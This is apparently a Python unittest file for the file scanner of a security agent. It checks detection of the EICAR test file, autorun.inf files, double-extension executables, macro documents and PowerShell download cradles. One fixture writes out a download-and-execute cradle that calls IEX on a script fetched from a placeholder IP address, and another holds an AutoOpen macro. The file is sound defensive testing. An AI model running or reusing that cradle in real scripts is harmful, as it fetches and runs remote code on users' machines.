"""The content scanner, tested against real files.

The EICAR file used here is the industry standard antivirus test file: it is
harmless by construction (it cannot execute), and every real engine detects it,
which is exactly why it is the honest way to show a signature hit.

Run with:  python tests/run_tests.py
"""
from __future__ import annotations

import os
import sys
import tempfile
import unittest
import zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from thertix_agent import scanner  # noqa: E402

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"

CRADLE_PS1 = (
    "$c = New-Object Net.WebClient\n"
    "IEX $c.DownloadString('http://198.51.100.9/a.ps1')\n"
)

BENIGN_PS1 = (
    "# tidy up the downloads folder\n"
    "Invoke-WebRequest -Uri 'https://example.com/report.txt' -OutFile '.\\report.txt'\n"
    "Write-Host 'done'\n"
)


def write(path: str, data: bytes) -> str:
    with open(path, "wb") as fh:
        fh.write(data)
    return path


class ScannerTest(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.mkdtemp(prefix="sentinel-scan-")
        self.cfg = {"scanner": {"use_defender": False}}

    def path(self, name: str) -> str:
        return os.path.join(self.tmp, name)

    # ------------------------------------------------------------- signatures
    def test_eicar_is_malicious_by_hash(self) -> None:
        target = write(self.path("eicar.com"), EICAR)
        result = scanner.scan_file(target, self.cfg)
        self.assertEqual(result["verdict"], "malicious")
        self.assertEqual(result["sha256"], EICAR_SHA256)
        ids = [f["id"] for f in result["findings"]]
        self.assertIn("client_hash_signature", ids)
        self.assertIn("hash", result["layers"])

    def test_eicar_marker_inside_a_larger_file(self) -> None:
        target = write(self.path("notes.txt"), b"harmless header\n" + EICAR + b"\ntail\n")
        result = scanner.scan_file(target, self.cfg)
        self.assertEqual(result["verdict"], "malicious")

    def test_extra_signature_file_is_merged(self) -> None:
        sample = write(self.path("sample.bin"), b"some bytes that are not malware")
        digest = scanner.sha256_of(sample)
        sig_file = self.path("my-signatures.json")
        with open(sig_file, "w", encoding="utf-8") as fh:
            fh.write('{"version":"test","hashes":{"%s":{"name":"my sample","severity":"critical"}}}' % digest)
        cfg = {"scanner": {"use_defender": False, "signature_file": sig_file}}
        scanner._SIGNATURE_CACHE["key"] = None  # do not reuse a cached load
        result = scanner.scan_file(sample, cfg)
        self.assertEqual(result["verdict"], "malicious")
        self.assertTrue(any("my sample" in f["title_en"] for f in result["findings"]))

    # ---------------------------------------------------------------- content
    def test_powershell_download_cradle_is_malicious(self) -> None:
        target = write(self.path("stage2.ps1"), CRADLE_PS1.encode())
        result = scanner.scan_file(target, self.cfg)
        self.assertEqual(result["verdict"], "malicious")
        self.assertIn("client_ps_download_cradle", [f["id"] for f in result["findings"]])

    def test_ordinary_script_is_not_blocked(self) -> None:
        """A plain Invoke-WebRequest is suspicious at most, never blocked."""
        target = write(self.path("housekeeping.ps1"), BENIGN_PS1.encode())
        result = scanner.scan_file(target, self.cfg)
        self.assertNotEqual(result["verdict"], "malicious")
        self.assertIn(result["verdict"], ("clean", "suspicious"))

    def test_autorun_inf(self) -> None:
        target = write(self.path("autorun.inf"), b"[autorun]\nopen=setup.exe\nshellexecute=setup.exe\n")
        result = scanner.scan_file(target, self.cfg)
        self.assertEqual(result["verdict"], "malicious")
        self.assertIn("client_autorun_inf", [f["id"] for f in result["findings"]])

    def test_clean_text_file(self) -> None:
        target = write(self.path("readme.txt"), b"Just a shopping list: milk, bread.\n")
        result = scanner.scan_file(target, self.cfg)
        self.assertEqual(result["verdict"], "clean")
        self.assertEqual(result["findings"], [])

    def test_disabled_content_rule_is_skipped(self) -> None:
        target = write(self.path("stage2.ps1"), CRADLE_PS1.encode())
        cfg = {"scanner": {"use_defender": False, "disabled_content_rules": ["client_ps_download_cradle"]}}
        result = scanner.scan_file(target, cfg)
        self.assertNotIn("client_ps_download_cradle", [f["id"] for f in result["findings"]])

    # -------------------------------------------------------------- structure
    def test_double_extension_and_fake_pe(self) -> None:
        target = write(self.path("invoice.pdf.exe"), b"this is not a program\n")
        result = scanner.scan_file(target, self.cfg)
        ids = [f["id"] for f in result["findings"]]
        self.assertIn("client_double_extension", ids)
        self.assertIn("client_fake_pe", ids)
        self.assertEqual(result["verdict"], "malicious")

    def test_real_pe_header_is_not_a_fake_pe(self) -> None:
        target = write(self.path("tool.exe"), b"MZ" + b"\x00" * 200)
        result = scanner.scan_file(target, self.cfg)
        self.assertNotIn("client_fake_pe", [f["id"] for f in result["findings"]])

    def test_archive_entry_with_double_extension(self) -> None:
        target = self.path("bundle.zip")
        with zipfile.ZipFile(target, "w") as archive:
            archive.writestr("photos/invoice.pdf.exe", b"nope")
            archive.writestr("photos/run.ps1", CRADLE_PS1)
        result = scanner.scan_file(target, self.cfg)
        ids = [f["id"] for f in result["findings"]]
        self.assertIn("client_archive_double_extension", ids)
        self.assertIn("client_ps_download_cradle", ids)

    def test_macro_document_with_autoexec(self) -> None:
        target = self.path("offer.docm")
        with zipfile.ZipFile(target, "w") as archive:
            archive.writestr("[Content_Types].xml", "<Types/>")
            archive.writestr("word/vbaProject.bin", "Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub")
        result = scanner.scan_file(target, self.cfg)
        ids = [f["id"] for f in result["findings"]]
        self.assertIn("client_macro_present", ids)
        self.assertIn("client_macro_autoexec", ids)

    # ------------------------------------------------------------------- misc
    def test_missing_file_returns_error_result(self) -> None:
        result = scanner.scan_file(self.path("nope.bin"), self.cfg)
        self.assertEqual(result["verdict"], "error")
        self.assertIn("not a file", result["notes"])

    def test_verdict_thresholds(self) -> None:
        self.assertEqual(scanner.verdict_for([], {})[0], "clean")
        self.assertEqual(scanner.verdict_for([{"id": "x", "score": 25}], {})[0], "suspicious")
        self.assertEqual(scanner.verdict_for([{"id": "x", "score": 50}], {})[0], "malicious")
        self.assertEqual(scanner.verdict_for([{"id": "client_hash_signature", "score": 0}], {})[0], "malicious")

    def test_scan_tree_finds_the_bad_file_among_good_ones(self) -> None:
        os.makedirs(self.path("sub"), exist_ok=True)
        write(self.path("sub/evil.ps1"), CRADLE_PS1.encode())
        write(self.path("sub/notes.txt"), b"hello\n")
        write(self.path("holiday.jpg"), b"\xff\xd8\xff\xe0 not really a jpeg")
        summary = scanner.scan_tree(self.tmp, self.cfg, use_defender=False)
        self.assertEqual(len(summary["malicious"]), 1)
        self.assertTrue(summary["malicious"][0]["path"].endswith("evil.ps1"))
        # the jpeg is counted, not hashed, unless hash_media is on
        self.assertGreaterEqual(summary["files_skipped"], 1)

    def test_media_is_hashed_when_asked(self) -> None:
        write(self.path("holiday.jpg"), EICAR)
        cfg = {"scanner": {"use_defender": False, "hash_media": True}}
        summary = scanner.scan_tree(self.tmp, cfg, use_defender=False)
        self.assertEqual(len(summary["malicious"]), 1)


if __name__ == "__main__":
    unittest.main()
